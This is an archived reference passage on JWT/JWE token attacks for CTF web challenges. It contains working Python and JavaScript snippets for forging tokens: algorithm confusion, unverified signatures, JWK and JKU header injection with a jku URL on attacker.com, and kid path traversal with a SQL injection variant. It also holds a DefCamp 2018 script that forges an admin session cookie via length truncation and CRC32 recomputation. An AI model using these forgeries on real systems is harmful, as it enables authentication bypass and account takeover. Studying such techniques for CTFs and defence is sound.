# CTF Web - JWT & JWE Token Attacks (archived sections)

<!-- Moved out of ctf-web/auth-jwt.md by the diet (step 5). Each block below is the pre-diet text of
     one section or line range; reduced sections are archived whole, including the
     lines that stayed in the live file. See DIET_REPORT.md. -->

<!-- diet: archive | concept | pre-diet lines 17-56 | Generic prose; JWE forgery and kid/jku/jwk are covered concretely elsewhere in the file, the rest is defensive advice -->
## Modern JWT/JWE Additions (2025/2026)

### JWE public-key forgery when the public key is exposed

If the application encrypts sensitive claims with JWE and exposes the public key (for example via JWKS, `/api/key`, or a static config file), an attacker can encrypt arbitrary claims with the public key and submit them to the server. If the server decrypts and trusts those claims without additional validation, the app effectively accepts attacker-signed or attacker-encrypted state.

**Quick detection:** look for 5-part compact JWE values (`header.encrypted_key.iv.ciphertext.tag`) and public key endpoints in `.well-known`, metadata pages, config files, or app diagnostics.

**Exploit pattern:**
1. fetch the server's public key
2. encrypt a forged JSON payload with `RSA-OAEP-*` / `A256GCM`
3. send the token as cookie/header
4. verify the server decrypts and trusts the forged claims

### JWT claim confusion: identity vs authorization claims

A common modern bug is trusting `email`, `username`, or `role` from the token after the server has already established an authenticated session or identity context. The app may compare token claims against the database but never rebind them to the actual user record.

**Checks:**
- compare `sub`, `oid`, `email`, `role`, and `scope`
- ensure `sub` is immutable and not user-controlled
- verify that the server re-checks the DB or IdP before granting elevated permissions

### JWT replay and stale session acceptance

When a challenge allows JWT replay, the old token can be reused after a password reset, MFA change, or admin demotion. This is often a state machine bug rather than a crypto bug.

**Priority checks:** reissue token on password change, invalidate previous tokens, and require short-lived access tokens with server-side revocation or refresh-token rotation.

### KID/JKU/JWK confusion with URL fetches

A modern variant of JWT forgery is to make the server fetch a key from a remote or local path controlled by the token. The server then trusts the fetched key to verify the signature. If the URL or path is not strictly validated, the app turns into an SSRF-to-token-forgery primitive.

**Example patterns:**
- `kid` path traversal into `/dev/null` or a predictable file
- `jku` pointing to an attacker-controlled JWKS endpoint
- embedded `jwk` object with attacker-generated key material

---

<!-- diet: archive | concept | pre-diet lines 57-59 | Textbook alg:none -->
## Algorithm None
Remove signature, set `"alg": "none"` in header.

<!-- diet: archive | concept | pre-diet lines 60-67 | Textbook RS256-to-HS256 confusion -->
## Algorithm Confusion (RS256 to HS256)
App accepts both RS256 and HS256, uses public key for both:
```javascript
const jwt = require('jsonwebtoken');
const publicKey = '-----BEGIN PUBLIC KEY-----\n...\n-----END PUBLIC KEY-----';
const token = jwt.sign({ username: 'admin' }, publicKey, { algorithm: 'HS256' });
```

<!-- diet: archive | concept | pre-diet lines 74-87 | Textbook unverified-signature payload swap -->
## Unverified Signature (Crypto-Cat)
Server decodes JWT without verifying the signature. Modify payload claims and re-encode with the original (unchecked) signature:
```python
import jwt, base64, json

token = "eyJ..."
parts = token.split('.')
payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))
payload['sub'] = 'administrator'
new_payload = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b'=').decode()
forged = f"{parts[0]}.{new_payload}.{parts[2]}"
```
**Key insight:** Some JWT libraries have separate `decode()` (no verification) and `verify()` functions. If the server uses `decode()` only, the signature is never checked.

<!-- diet: archive | concept | pre-diet lines 88-107 | Textbook embedded-JWK forgery (PortSwigger lab level) -->
## JWK Header Injection (Crypto-Cat)
Server accepts JWK (JSON Web Key) embedded in JWT header without validation. Sign with attacker-generated RSA key, embed matching public key:
```python
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.backends import default_backend
import jwt, base64

private_key = rsa.generate_private_key(65537, 2048, default_backend())
public_numbers = private_key.public_key().public_numbers()

jwk = {
    "kty": "RSA",
    "kid": original_header['kid'],
    "e": base64.urlsafe_b64encode(public_numbers.e.to_bytes((public_numbers.e.bit_length() + 7) // 8, 'big')).rstrip(b'=').decode(),
    "n": base64.urlsafe_b64encode(public_numbers.n.to_bytes((public_numbers.n.bit_length() + 7) // 8, 'big')).rstrip(b'=').decode()
}
forged = jwt.encode({"sub": "administrator"}, private_key, algorithm='RS256', headers={'jwk': jwk})
```
**Key insight:** Server extracts the public key from the token itself instead of using a stored key. Attacker controls both the key and the signature.

<!-- diet: archive | concept | pre-diet lines 108-123 | Textbook jku forgery -->
## JKU Header Injection (Crypto-Cat)
Server fetches public key from URL specified in JKU (JSON Key URL) header without URL validation:
```python
# 1. Host JWKS at attacker-controlled URL
jwks = {"keys": [attacker_jwk]}  # POST to webhook.site or attacker server

# 2. Forge token pointing to attacker JWKS
forged = jwt.encode(
    {"sub": "administrator"},
    attacker_private_key,
    algorithm='RS256',
    headers={'jku': 'https://attacker.com/.well-known/jwks.json'}
)
```
**Key insight:** Combines SSRF with token forgery. Server makes an outbound request to fetch the key, trusting whatever URL the token specifies.

<!-- diet: reduce | writeup | pre-diet lines 124-141 | Textbook kid traversal; keep only the compact payload variants list -->
## KID Path Traversal (Crypto-Cat)
KID (Key ID) header used in file path construction for key lookup. Point to predictable file:
```python
# /dev/null returns empty bytes -> HMAC key is empty string
forged = jwt.encode(
    {"sub": "administrator"},
    '',  # Empty string as secret
    algorithm='HS256',
    headers={"kid": "../../../dev/null"}
)
```
**Variants:**
- `../../../dev/null` → empty key
- `../../../proc/sys/kernel/hostname` → predictable key content
- SQL injection in KID: `' UNION SELECT 'known-secret' --` (if KID queries a database)

**Key insight:** KID is meant to select which key to use for verification. When used in file paths or SQL queries without sanitization, it becomes an injection vector.

<!-- diet: reduce | writeup | pre-diet lines 196-224 | DefCamp 2018; pattern line carries cookie layout and truncation+CRC trick, script is challenge-specific -->
## AES Cookie Length-Field Truncation + CRC32 Swap (DefCamp 2018)

**Pattern:** A session cookie has the shape `AES(key¡value÷...¡)+<len>+<CRC32>`. The application parses the decrypted blob up to `<len>` bytes and trusts a CRC32 checksum for integrity. During registration the attacker controls the plaintext: embed `id¡1¡` early in the username, shorten `<len>` to truncate at that point, and recompute the CRC32 over the shortened payload. The deserializer now sees `id=1` (admin) and the CRC32 check still passes because CRC32 is not a MAC.

```python
import struct, zlib, requests, base64

# 1. Register with a username that embeds the target field early.
#    The challenge stores fields as key\xa1value\xf7, AES-encrypts them,
#    then appends a 2-byte length and a 4-byte CRC32.
payload_fields = b"name\xa1attacker\xf7id\xa11\xf7role\xa1user\xf7"
# 2. Grab the encrypted cookie the server set.
sess = requests.Session()
sess.post("http://target/register",
          data={"user": "attacker", "pass": "x", "payload": payload_fields})
cookie = base64.b64decode(sess.cookies["session"])
ct, rest = cookie[:-6], cookie[-6:]          # split off length + CRC32
# 3. Truncate: keep only bytes up to and including "id\xa11\xf7"
truncated_plain = b"name\xa1attacker\xf7id\xa11\xf7"
new_len = struct.pack("<H", len(truncated_plain))
new_crc = struct.pack("<I", zlib.crc32(ct[: len(truncated_plain)]))
forged = base64.b64encode(ct[: len(truncated_plain)] + new_len + new_crc)
sess.cookies["session"] = forged.decode()
print(sess.get("http://target/admin").text)
```

**Key insight:** CRC32 is a checksum, not a message authentication code — it is linear, so flipping any bit in the ciphertext and recomputing the CRC yields a still-"valid" cookie. Combined with a length field that tells the parser how many bytes to decode, the attacker can truncate (or extend) the plaintext at any point. Audit cookies that decrypt to a length-prefixed payload and watch for the signature algorithm: if it is `crc32`, `adler32`, `md5`, or anything that is not an HMAC/AEAD, assume forgery.

**References:** DefCamp CTF Qualification 2018 — Get Admin, writeup 11430

<!-- diet: removed | navigation | cross-file pointer sentences made stale by the archive/split; the SKILL.md index replaces them -->
For general auth bypass, access control, and session attacks, see [auth-and-access.md](auth-and-access.md). For OAuth/OIDC, SAML, CI/CD credential theft, and infrastructure auth attacks, see [auth-infra.md](auth-infra.md).
